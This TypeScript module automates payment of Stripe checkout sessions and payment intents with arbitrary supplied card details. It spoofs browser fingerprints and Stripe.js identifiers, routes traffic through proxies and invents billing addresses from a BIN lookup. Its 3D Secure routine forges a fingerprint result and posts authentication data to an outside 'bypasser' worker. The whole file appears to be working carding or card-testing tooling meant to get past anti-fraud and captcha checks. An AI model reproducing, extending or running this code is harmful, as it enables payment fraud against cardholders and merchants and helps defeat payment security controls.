import { randomInt } from "node:crypto";
import { baseHeaders, formatAmount, lookupBin, proxiedFetch, randHex, randUuid, randomAddress, userAgent } from "@/integrations/checkouters/common";
import type { RawOutcome } from "@/models/checkouter";

const stripeJsVersions = [
  "stripe.js/ebbd885975; stripe-js-v3/ebbd885975; checkout",
  "stripe.js/b5251234a8; stripe-js-v3/b5251234a8; checkout",
  "stripe.js/d3c1f87a2b; stripe-js-v3/d3c1f87a2b; checkout",
];

const browserProfiles = [
  { ua: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36", chUa: '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"', platform: '"Windows"', languages: "en-US,en;q=0.9", tzName: "America/New_York" },
  { ua: "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36", chUa: '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"', platform: '"macOS"', languages: "en-US,en;q=0.9", tzName: "America/Los_Angeles" },
  { ua: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36", chUa: '"Chromium";v="130", "Google Chrome";v="130", "Not?A_Brand";v="99"', platform: '"Windows"', languages: "en-US,en;q=0.9,es;q=0.8", tzName: "America/Chicago" },
  { ua: "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36", chUa: '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"', platform: '"Linux"', languages: "de-DE,de;q=0.9,en-US;q=0.8,en;q=0.7", tzName: "Europe/Berlin" },
  { ua: "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15", chUa: '"Safari";v="18.2", "Apple";v="605.1.15"', platform: '"macOS"', languages: "en-IN,en;q=0.9,hi;q=0.8", tzName: "Asia/Kolkata" },
];

type BrowserProfile = (typeof browserProfiles)[number];

function pickProfile(): BrowserProfile {
  const index = randomInt(0, browserProfiles.length);
  return browserProfiles[index] ?? browserProfiles[0]!;
}

function pickStripeJs(): string {
  const index = randomInt(0, stripeJsVersions.length);
  return stripeJsVersions[index] ?? stripeJsVersions[0]!;
}

function browserHeaders(): Record<string, string> {
  const profile = pickProfile();
  return {
    "User-Agent": profile.ua,
    "Accept-Language": profile.languages,
    "sec-fetch-dest": "empty",
    "sec-fetch-mode": "cors",
    "sec-fetch-site": "same-site",
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": profile.platform,
    "sec-ch-ua": profile.chUa,
  };
}

function tryDecodeXor5(encoded: string): string | undefined {
  try {
    const padded = encoded + "=".repeat((4 - (encoded.length % 4)) % 4);
    const buffer = Buffer.from(padded, "base64");
    if (buffer.length === 0) return undefined;
    let decoded = "";
    for (const byte of buffer) {
      decoded += String.fromCharCode(byte ^ 5);
    }
    const match = decoded.match(/pk_(?:live|test)_[A-Za-z0-9]+/);
    return match?.[0];
  } catch {
    return undefined;
  }
}

function decodePublishableKey(fragment: string): string | undefined {
  let decoded: string;
  try {
    decoded = decodeURIComponent(fragment);
  } catch {
    decoded = fragment;
  }
  const candidates: string[] = [];
  const slash = decoded.indexOf("/");
  if (slash >= 0) candidates.push(decoded.slice(slash + 1));
  candidates.push(decoded.startsWith("fid") ? decoded.slice(3) : decoded);
  candidates.push(decoded);
  for (const candidate of candidates) {
    const key = tryDecodeXor5(candidate);
    if (key) return key;
  }
  return undefined;
}

export function parseCheckoutUrl(checkoutUrl: string): { sessionId: string; pk: string } {
  const parsed = new URL(checkoutUrl);
  const pathQuery = parsed.pathname + (parsed.search ? parsed.search : "");
  const sessionMatch = pathQuery.match(/cs_(?:live|test)_[A-Za-z0-9]+/);
  if (!sessionMatch?.[0]) {
    throw new Error("Could not find a Checkout Session id (cs_...) in the URL. Paste the full checkout URL.");
  }
  const fragment = parsed.hash ? parsed.hash.slice(1) : "";
  if (!fragment) {
    throw new Error("The checkout URL is missing its '#' fragment. Copy the complete URL from the address bar.");
  }
  const pk = decodePublishableKey(fragment);
  if (!pk) {
    throw new Error("Could not read the checkout key from the URL. Paste the full, unmodified checkout URL.");
  }
  return { sessionId: sessionMatch[0], pk };
}

function extractSessionId(checkoutUrl: string): string {
  const parsed = new URL(checkoutUrl);
  const pathQuery = parsed.pathname + (parsed.search ? parsed.search : "");
  const sessionMatch = pathQuery.match(/cs_(?:live|test)_[A-Za-z0-9]+/);
  if (!sessionMatch?.[0]) {
    throw new Error("Could not find a Checkout Session id (cs_...) in the URL. Paste the full checkout URL.");
  }
  return sessionMatch[0];
}

async function scrapePublishableKey(
  input: StripeInput,
  checkoutUrl: string,
  sessionId: string,
): Promise<string> {
  const origin = new URL(checkoutUrl).origin;
  const pageUrl = `${origin}/g/pay/${sessionId}`;
  const response = await proxiedFetch(input.fetch, input.proxyUrl, pageUrl, {
    headers: {
      ...browserHeaders(),
      "User-Agent": userAgent,
      Accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
      "sec-fetch-dest": "document",
      "sec-fetch-mode": "navigate",
      "sec-fetch-site": "none",
    },
    redirect: "follow",
    signal: AbortSignal.timeout(18000),
  });
  const html = await response.text().catch(() => "");
  const keyMatch = html.match(/pk_(?:live|test)_[A-Za-z0-9]+/);
  if (!keyMatch?.[0]) {
    throw new Error(
      `Could not read the checkout key from the page (HTTP ${response.status}). Paste the full checkout URL including its '#' fragment.`,
    );
  }
  return keyMatch[0];
}

export async function resolveStripeCheckout(
  input: StripeInput,
  checkoutUrl: string,
): Promise<{ sessionId: string; pk: string }> {
  const parsed = new URL(checkoutUrl);
  const sessionId = extractSessionId(checkoutUrl);
  const fragment = parsed.hash ? parsed.hash.slice(1) : "";
  const pk = fragment ? decodePublishableKey(fragment) : undefined;
  if (pk) {
    return { sessionId, pk };
  }
  return { sessionId, pk: await scrapePublishableKey(input, checkoutUrl, sessionId) };
}

type JsonRecord = Record<string, unknown>;

function asRecord(value: unknown): JsonRecord {
  return value && typeof value === "object" && !Array.isArray(value) ? (value as JsonRecord) : {};
}

function requiresTos(session: JsonRecord): boolean {
  const consent = asRecord(session.consent_collection ?? session.consent_collection_options);
  if (consent.terms_of_service === "required" || consent.terms_of_service === true) return true;
  const required = asRecord(session.consent ?? session.required_consents);
  return required.terms_of_service === "required" || required.terms_of_service === "accepted";
}

function sessionEnforcesCaptcha(session: JsonRecord): boolean {
  const flags = asRecord(session.feature_flags);
  if (
    flags.checkout_passive_captcha ||
    flags.checkout_enable_link_api_passive_hcaptcha ||
    flags.checkout_enable_link_api_hcaptcha_rqdata ||
    flags.checkout_hcaptcha_redundancy_treatment_1_enabled
  ) {
    return true;
  }
  if (session.rqdata || session.site_key) return true;
  return Boolean(asRecord(session.link_settings).hcaptcha_rqdata);
}

export type StripeCard = {
  readonly number: string;
  readonly cvv: string;
  readonly month: number;
  readonly year: number;
};

export type StripeInput = {
  readonly card: StripeCard;
  readonly proxyUrl?: string;
  readonly fetch: typeof fetch;
  readonly email?: string;
  readonly name?: string;
  readonly country?: string;
  readonly postalCode?: string;
  readonly addressLine1?: string;
  readonly city?: string;
  readonly state?: string;
  readonly phone?: string;
  readonly returnUrl?: string;
};

type SessionInit = JsonRecord;

async function fetchSession(
  input: StripeInput,
  sessionId: string,
  pk: string,
): Promise<SessionInit> {
  const profile = pickProfile();
  const body = new URLSearchParams({
    key: pk,
    eid: "NA",
    browser_locale: profile.languages.split(",")[0] || "en-US",
    browser_timezone: profile.tzName,
    redirect_type: "url",
  });
  const response = await proxiedFetch(input.fetch, input.proxyUrl, `https://api.stripe.com/v1/payment_pages/${sessionId}/init`, {
    method: "POST",
    headers: { ...browserHeaders(), "Content-Type": "application/x-www-form-urlencoded", Accept: "application/json" },
    body: body.toString(),
    signal: AbortSignal.timeout(18000),
  });
  const data = asRecord(await response.json().catch(() => ({})));
  if (response.status !== 200 || data.error) {
    const message = String(asRecord(data.error).message ?? `HTTP ${response.status}`);
    if (/no longer available|expired|completed|already been paid|closed/i.test(message)) {
      throw new Error("This checkout session has expired or has already been completed.");
    }
    throw new Error(`Unable to load checkout session: ${message}`);
  }
  return data;
}

async function createPaymentMethod(
  input: StripeInput,
  pk: string,
  sessionId: string,
  session: JsonRecord,
): Promise<string> {
  const params = new URLSearchParams({
    type: "card",
    "card[number]": input.card.number.replace(/\s/g, ""),
    "card[cvc]": input.card.cvv,
    "card[exp_month]": String(input.card.month),
    "card[exp_year]": String(input.card.year),
    "billing_details[name]": (input.name ?? "@WASVICTUS").trim(),
  });
  const sessionCustomer = asRecord(session.customer_details).email ?? asRecord(session.payment_intent).receipt_email;
  const strictEmail = session.customer_email ?? sessionCustomer;
  params.set(
    "billing_details[email]",
    typeof strictEmail === "string" && strictEmail
      ? strictEmail
      : input.email?.trim() || "hello@wasvictus.com",
  );
  const bin = await lookupBin(input.fetch, input.proxyUrl, input.card.number);
  const country = (input.country ?? bin.country).toUpperCase();
  const address = randomAddress(country);
  params.set("billing_details[address][country]", country);
  params.set("billing_details[address][postal_code]", input.postalCode ?? address.zip);
  const line1 = input.addressLine1?.trim() || address.line1;
  if (line1) params.set("billing_details[address][line1]", line1);
  params.set("billing_details[address][city]", (input.city ?? address.city).trim());
  params.set("billing_details[address][state]", (input.state ?? address.state).trim());
  params.set("billing_details[phone]", input.phone ?? `${address.phonePrefix}${randomInt(1000000, 9999999)}`);
  params.set("guid", randHex(32));
  params.set("muid", randHex(32));
  params.set("sid", randHex(32));
  params.set("key", pk);
  params.set("payment_user_agent", pickStripeJs());
  params.set("client_attribution_metadata[client_session_id]", randUuid());
  params.set("client_attribution_metadata[checkout_session_id]", sessionId);
  params.set("client_attribution_metadata[merchant_integration_source]", "checkout");
  params.set("client_attribution_metadata[merchant_integration_version]", "hosted_checkout");
  params.set("client_attribution_metadata[payment_method_selection_flow]", "merchant_specified");

  const response = await proxiedFetch(input.fetch, input.proxyUrl, "https://api.stripe.com/v1/payment_methods", {
    method: "POST",
    headers: { ...browserHeaders(), "Content-Type": "application/x-www-form-urlencoded", Accept: "application/json" },
    body: params.toString(),
    signal: AbortSignal.timeout(18000),
  });
  const data = asRecord(await response.json().catch(() => ({})));
  const id = data.id;
  if (response.status !== 200 || typeof id !== "string" || !id) {
    const err = asRecord(data.error);
    const message = String(err.message ?? `HTTP ${response.status}`);
    if (message.includes("publishable key tokenization")) {
      throw new Error("This merchant has disabled direct card tokenization. Payment cannot be completed programmatically for this checkout.");
    }
    throw new Error(`Could not process card: ${message}`);
  }
  return id;
}

async function getSuccessRedirect(
  input: StripeInput,
  sessionId: string,
  pk: string,
  session: JsonRecord,
): Promise<string | undefined> {
  for (let attempt = 0; attempt < 4; attempt += 1) {
    try {
      const response = await proxiedFetch(input.fetch, input.proxyUrl, `https://api.stripe.com/v1/payment_pages/${sessionId}/poll?key=${encodeURIComponent(pk)}`, {
        headers: { Accept: "application/json" },
        signal: AbortSignal.timeout(15000),
      });
      const data = asRecord(await response.json().catch(() => ({})));
      const sessionObj = asRecord(data.session);
      const redirect =
        data.redirect ?? data.redirect_url ?? sessionObj.redirect ?? sessionObj.success_url ?? data.success_url;
      if (typeof redirect === "string" && redirect) {
        return redirect.replace("{CHECKOUT_SESSION_ID}", sessionId);
      }
      if (asRecord(data.error).code === "checkout_not_active_session") break;
    } catch {
      void 0;
    }
    await new Promise((resolve) => setTimeout(resolve, 1500));
  }
  const fallback = session.success_url ?? session.redirect_on_completion;
  if (typeof fallback === "string" && fallback) {
    return fallback.replace("{CHECKOUT_SESSION_ID}", sessionId);
  }
  return undefined;
}

async function confirmSession(
  input: StripeInput,
  sessionId: string,
  pk: string,
  pmId: string,
  expectedAmount: number,
  _amountStr: string,
  session: JsonRecord,
  guid: string,
  muid: string,
  sid: string,
  clientSessionId: string,
): Promise<RawOutcome> {
  const group = asRecord(session.line_item_group);

  const buildParams = (withConsent: boolean): URLSearchParams => {
    const params = new URLSearchParams({
      key: pk,
      eid: "NA",
      payment_method: pmId,
      expected_amount: String(expectedAmount),
      expected_payment_method_type: "card",
      "last_displayed_line_item_group_details[subtotal]": String(group.subtotal ?? expectedAmount),
      "last_displayed_line_item_group_details[total_exclusive_tax]": "0",
      "last_displayed_line_item_group_details[total_inclusive_tax]": "0",
      "last_displayed_line_item_group_details[total_discount_amount]": "0",
      "last_displayed_line_item_group_details[shipping_rate_amount]": "0",
      guid,
      muid,
      sid,
      version: "ebbd885975",
      "client_attribution_metadata[client_session_id]": clientSessionId,
      "client_attribution_metadata[checkout_session_id]": sessionId,
      "client_attribution_metadata[merchant_integration_source]": "checkout",
      "client_attribution_metadata[merchant_integration_version]": "hosted_checkout",
      "client_attribution_metadata[payment_method_selection_flow]": "merchant_specified",
    });
    if (typeof session.init_checksum === "string" && session.init_checksum) {
      params.set("init_checksum", session.init_checksum);
    }
    if (withConsent) params.set("consent[terms_of_service]", "accepted");
    if (input.returnUrl) params.set("return_url", input.returnUrl);
    return params;
  };

  const doPost = async (params: URLSearchParams): Promise<{ status: number; data: JsonRecord }> => {
    const response = await proxiedFetch(input.fetch, input.proxyUrl, `https://api.stripe.com/v1/payment_pages/${sessionId}/confirm`, {
      method: "POST",
      headers: { ...browserHeaders(), "Content-Type": "application/x-www-form-urlencoded", Accept: "application/json" },
      body: params.toString(),
      signal: AbortSignal.timeout(25000),
    });
    return { status: response.status, data: asRecord(await response.json().catch(() => ({}))) };
  };

  const looksLikeTosError = (data: JsonRecord): boolean => {
    const err = asRecord(data.error);
    const text = `${String(err.message ?? "")} ${String(err.code ?? "")} ${String(err.param ?? "")}`.toLowerCase();
    return text.includes("terms of service") || text.includes("terms_of_service");
  };

  let consentSent = requiresTos(session);
  let result = await doPost(buildParams(consentSent));
  if (!consentSent && (result.status !== 200 || result.data.error) && looksLikeTosError(result.data)) {
    consentSent = true;
    result = await doPost(buildParams(true));
  }

  if (result.status !== 200 || result.data.error) {
    const err = asRecord(result.data.error);
    const rawMessage = String(err.message ?? `Payment failed (HTTP ${result.status}).`);
    const reason = String(asRecord(err.extra_fields).confirm_error_reason ?? "");
    const param = String(err.param ?? "");
    let message = rawMessage;
    let blockReason: string | undefined;
    if (reason || param) {
      const detail = reason || `missing/invalid field: ${param}`;
      message = `Stripe could not confirm the checkout — reason: ${detail}.` + (param ? ` (field: ${param})` : "");
      blockReason = reason || undefined;
    } else if (err.code === "checkout_confirm_error" && sessionEnforcesCaptcha(session)) {
      blockReason = "hcaptcha";
      message = `hCaptcha / anti-bot verification likely required. Original Stripe error: "${rawMessage}"`;
    }
    return { status: "failed", message: `${message}${blockReason ? ` [${blockReason}]` : ""}` };
  }

  const pi = asRecord(result.data.payment_intent) ?? result.data;
  const piStatus = String(pi.status ?? result.data.status ?? "unknown");
  const paymentIntentId = String(pi.id ?? "");
  const nextAction = asRecord(pi.next_action ?? result.data.next_action);

  if (piStatus === "succeeded" || piStatus === "requires_capture") {
    await getSuccessRedirect(input, sessionId, pk, session);
    return { status: "succeeded", message: "Payment completed successfully." };
  }

  if (piStatus === "requires_action" || piStatus === "requires_source_action" || Object.keys(nextAction).length > 0) {
    const sdk = asRecord(nextAction.use_stripe_sdk);
    const threeDsSource = sdk.three_d_secure_2_source ?? sdk.source;
    const serverTransId = sdk.server_transaction_id;
    const merchant = sdk.merchant;
    const clientSecret = pi.client_secret;
    if (typeof threeDsSource === "string" && typeof clientSecret === "string") {
      const settled = await run3ds2Fingerprint(
        input.fetch,
        input.proxyUrl,
        threeDsSource,
        typeof serverTransId === "string" ? serverTransId : undefined,
        typeof merchant === "string" ? merchant : undefined,
        pk,
        paymentIntentId,
        clientSecret,
      );
      if (settled) return settled;
    }
    return {
      status: "requires_action",
      message: nextAction.type === "use_stripe_sdk" ? "The card requires 3D Secure authentication (interactive challenge required)." : "Additional authentication is required.",
    };
  }

  if (piStatus === "processing") {
    return { status: "processing", message: "Payment is processing." };
  }

  const lastErr = asRecord(pi.last_payment_error);
  return {
    status: "failed",
    message: String(lastErr.message ?? `Payment could not be completed (status: ${piStatus}).`),
  };
}

const threeDsWorkerUrl = "https://premium.dotbypasser0.workers.dev/v1/3ds2/authenticate";

async function run3ds2Fingerprint(
  fetchImpl: typeof fetch,
  proxyUrl: string | undefined,
  source: string,
  serverTransId: string | undefined,
  merchant: string | undefined,
  pk: string,
  paymentIntentId: string,
  clientSecret: string,
): Promise<RawOutcome | undefined> {
  try {
    const now = Date.now();
    const fingerprintData = serverTransId
      ? Buffer.from(JSON.stringify({ threeDSServerTransID: serverTransId })).toString("base64")
      : "";
    const frontendExecution = Buffer.from(
      JSON.stringify({
        fingerprintOutcome: "captured",
        fingerprintCompletedAt: now,
        fingerprintTimeout: 7,
        fingerprintStartedAt: now - 4000,
      }),
    ).toString("base64");
    if (merchant && fingerprintData) {
      await proxiedFetch(
        fetchImpl,
        proxyUrl,
        `https://hooks.stripe.com/3d_secure_2/fingerprint/${merchant}/${source}`,
        {
          method: "POST",
          headers: {
            Accept:
              "text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
            "Accept-Language": "en-US,en;q=0.9",
            "Cache-Control": "no-cache",
            Pragma: "no-cache",
            "Content-Type": "application/x-www-form-urlencoded",
            Origin: "https://methodurl.vcas.visa.com",
            Referer: "https://methodurl.vcas.visa.com/",
            Priority: "u=0, i",
            "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "iframe",
            "sec-fetch-mode": "navigate",
            "sec-fetch-site": "cross-site",
            "sec-fetch-storage-access": "active",
            "Upgrade-Insecure-Requests": "1",
            "User-Agent": userAgent,
          },
          body: new URLSearchParams({ threeDSMethodData: fingerprintData }).toString(),
          signal: AbortSignal.timeout(15000),
        },
      ).catch(() => undefined);
    }
    const browser = {
      fingerprintAttempted: true,
      fingerprintData,
      challengeWindowSize: null,
      threeDSCompInd: "Y",
      browserJavaEnabled: false,
      browserJavascriptEnabled: true,
      browserLanguage: "en-US",
      browserColorDepth: "24",
      browserScreenHeight: "864",
      browserScreenWidth: "1536",
      browserTZ: "-330",
      browserUserAgent: userAgent,
    };
    const body = new URLSearchParams({
      source,
      browser: JSON.stringify(browser),
      "one_click_authn_device_support[hosted]": "false",
      "one_click_authn_device_support[same_origin_frame]": "false",
      "one_click_authn_device_support[spc_eligible]": "true",
      "one_click_authn_device_support[webauthn_eligible]": "true",
      "one_click_authn_device_support[publickey_credentials_get_allowed]": "true",
      frontend_execution: frontendExecution,
      key: pk,
    });
    await proxiedFetch(fetchImpl, proxyUrl, threeDsWorkerUrl, {
      method: "POST",
      headers: {
        ...baseHeaders(),
        Accept: "application/json",
        "Cache-Control": "no-cache",
        Pragma: "no-cache",
        "Content-Type": "application/x-www-form-urlencoded",
        Origin: "https://js.stripe.com",
        Referer: "https://js.stripe.com/",
        Priority: "u=1, i",
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "cross-site",
      },
      body: body.toString(),
      signal: AbortSignal.timeout(30000),
    });
    const piResponse = await proxiedFetch(
      fetchImpl,
      proxyUrl,
      `https://api.stripe.com/v1/payment_intents/${paymentIntentId}?is_stripe_sdk=false&client_secret=${encodeURIComponent(clientSecret)}&key=${encodeURIComponent(pk)}`,
      { headers: { Accept: "application/json" }, signal: AbortSignal.timeout(15000) },
    );
    const pi = asRecord(await piResponse.json().catch(() => ({})));
    const piStatus = String(pi.status ?? "unknown");
    if (piStatus === "succeeded" || piStatus === "requires_capture") {
      return { status: "succeeded", message: "Payment completed successfully after 3D Secure authentication." };
    }
    if (piStatus === "processing") {
      return { status: "processing", message: "Payment is processing after 3D Secure authentication." };
    }
    if (piStatus === "requires_payment_method") {
      const lastErr = asRecord(pi.last_payment_error);
      return {
        status: "failed",
        message: String(lastErr.message ?? "The card was declined by the issuing bank after 3D Secure authentication."),
      };
    }
    return undefined;
  } catch {
    return undefined;
  }
}

export async function payCheckout(
  input: StripeInput,
  sessionId: string,
  pk: string,
): Promise<RawOutcome> {
  const session = await fetchSession(input, sessionId, pk);
  const paymentStatus = session.payment_status;
  if (typeof paymentStatus === "string" && paymentStatus !== "unpaid") {
    throw new Error("This checkout session has already been paid or is no longer payable.");
  }
  const group = asRecord(session.line_item_group);
  const pi = asRecord(session.payment_intent);
  const invoice = asRecord(session.invoice);
  const totalSummary = asRecord(session.total_summary);
  const currency = String(group.currency ?? session.currency ?? pi.currency ?? invoice.currency ?? "usd").toLowerCase();
  const isSubscription = session.mode === "subscription";
  const expectedAmount = Number(
    isSubscription
      ? (invoice.amount_due ?? totalSummary.due ?? 0)
      : (group.due ?? totalSummary.total ?? invoice.amount_due ?? totalSummary.due ?? pi.amount ?? 0),
  );
  const amountStr = formatAmount(expectedAmount, currency);
  const guid = randHex(32);
  const muid = randHex(32);
  const sid = randHex(32);
  const clientSessionId = randUuid();
  const pmId = await createPaymentMethod(input, pk, sessionId, session);
  return confirmSession(input, sessionId, pk, pmId, expectedAmount, amountStr, session, guid, muid, sid, clientSessionId);
}

export async function confirmIntent(
  input: StripeInput,
  pk: string,
  clientSecret: string,
): Promise<RawOutcome> {
  const secretIndex = clientSecret.indexOf("_secret_");
  if (secretIndex === -1) {
    throw new Error(`Invalid clientSecret format. It must contain '_secret_'. You passed: ${clientSecret}`);
  }
  const intentId = clientSecret.slice(0, secretIndex);
  if (!intentId.startsWith("pi_") && !intentId.startsWith("seti_")) {
    throw new Error(`Invalid intent prefix. Expected pi_ or seti_ (found ${intentId})`);
  }
  const isSetup = intentId.startsWith("seti_");
  const url = `https://api.stripe.com/v1/${isSetup ? "setup_intents" : "payment_intents"}/${intentId}/confirm`;
  const guid = randUuid();
  const muid = randHex(32);
  const sid = randHex(32);
  const clientSessionId = randUuid();

  const params = new URLSearchParams({
    "payment_method_data[type]": "card",
    "payment_method_data[card][number]": input.card.number.replace(/\s/g, ""),
    "payment_method_data[card][cvc]": input.card.cvv,
    "payment_method_data[card][exp_month]": String(input.card.month),
    "payment_method_data[card][exp_year]": String(input.card.year),
    "payment_method_data[guid]": guid,
    "payment_method_data[muid]": muid,
    "payment_method_data[sid]": sid,
    "payment_method_data[payment_user_agent]": "stripe.js/b5251234a8; stripe-js-v3/b5251234a8; card-element",
    "payment_method_data[referrer]": "https://llmgateway.io",
    "payment_method_data[client_attribution_metadata][client_session_id]": clientSessionId,
    "payment_method_data[client_attribution_metadata][merchant_integration_source]": "elements",
    "payment_method_data[client_attribution_metadata][merchant_integration_subtype]": "card-element",
    "payment_method_data[client_attribution_metadata][merchant_integration_version]": "2017",
    expected_payment_method_type: "card",
    use_stripe_sdk: "true",
    key: pk,
    client_secret: clientSecret,
  });
  const country = (input.country ?? "US").toUpperCase();
  params.set("payment_method_data[billing_details][address][country]", country);
  params.set("payment_method_data[billing_details][address][postal_code]", input.postalCode ?? "10001");
  params.set("payment_method_data[billing_details][address][line1]", input.addressLine1?.trim() || "123 Main St");
  if (input.city) params.set("payment_method_data[billing_details][address][city]", input.city.trim());
  if (input.state) params.set("payment_method_data[billing_details][address][state]", input.state.trim());
  else if (country === "US") params.set("payment_method_data[billing_details][address][state]", "NY");
  if (input.name) params.set("payment_method_data[billing_details][name]", input.name.trim());
  if (input.email) params.set("payment_method_data[billing_details][email]", input.email.trim());

  const response = await proxiedFetch(input.fetch, input.proxyUrl, url, {
    method: "POST",
    headers: {
      ...browserHeaders(),
      "Content-Type": "application/x-www-form-urlencoded",
      Accept: "application/json",
      Origin: "https://js.stripe.com",
      Referer: "https://js.stripe.com/",
    },
    body: params.toString(),
    signal: AbortSignal.timeout(15000),
  });
  const data = asRecord(await response.json().catch(() => ({})));
  if (response.status !== 200 || data.error) {
    const err = asRecord(data.error);
    return { status: "failed", message: String(err.message ?? "Payment failed.") };
  }
  const piStatus = String(data.status ?? "unknown");
  const nextAction = asRecord(data.next_action);
  if (piStatus === "succeeded" || piStatus === "requires_capture") {
    return { status: "succeeded", message: "Payment completed successfully." };
  }
  if (piStatus === "requires_action" || piStatus === "requires_source_action" || Object.keys(nextAction).length > 0) {
    const sdk = asRecord(nextAction.use_stripe_sdk);
    const threeDsSource = sdk.three_d_secure_2_source ?? sdk.source;
    const serverTransId = sdk.server_transaction_id;
    const merchant = sdk.merchant;
    if (typeof threeDsSource === "string") {
      const settled = await run3ds2Fingerprint(
        input.fetch,
        input.proxyUrl,
        threeDsSource,
        typeof serverTransId === "string" ? serverTransId : undefined,
        typeof merchant === "string" ? merchant : undefined,
        pk,
        intentId,
        clientSecret,
      );
      if (settled) return settled;
    }
    const authUrl =
      asRecord(nextAction.redirect_to_url).url ??
      sdk.stripe_js ??
      asRecord(nextAction.verify_with_microdeposits).hosted_verification_url;
    const is3ds = nextAction.type === "use_stripe_sdk";
    return {
      status: "requires_action",
      message: is3ds
        ? "The card requires 3D Secure authentication (interactive challenge required)."
        : `Additional authentication is required. ${typeof authUrl === "string" ? authUrl : ""}`.trim(),
    };
  }
  if (piStatus === "processing") {
    return { status: "processing", message: "Payment is processing." };
  }
  const lastErr = asRecord(data.last_payment_error);
  return {
    status: "failed",
    message: String(lastErr.message ?? `Payment could not be completed (status: ${piStatus}).`),
  };
}

export function isInvoiceUrl(url: string): boolean {
  try {
    const parsed = new URL(url);
    return parsed.hostname === "invoice.stripe.com" || parsed.pathname.includes("/invoice/");
  } catch {
    return url.includes("invoice.stripe.com") || url.includes("/invoice/");
  }
}

export function stripeHeaders(extra: Record<string, string> = {}): Record<string, string> {
  return { ...baseHeaders(), ...extra };
}

export { userAgent };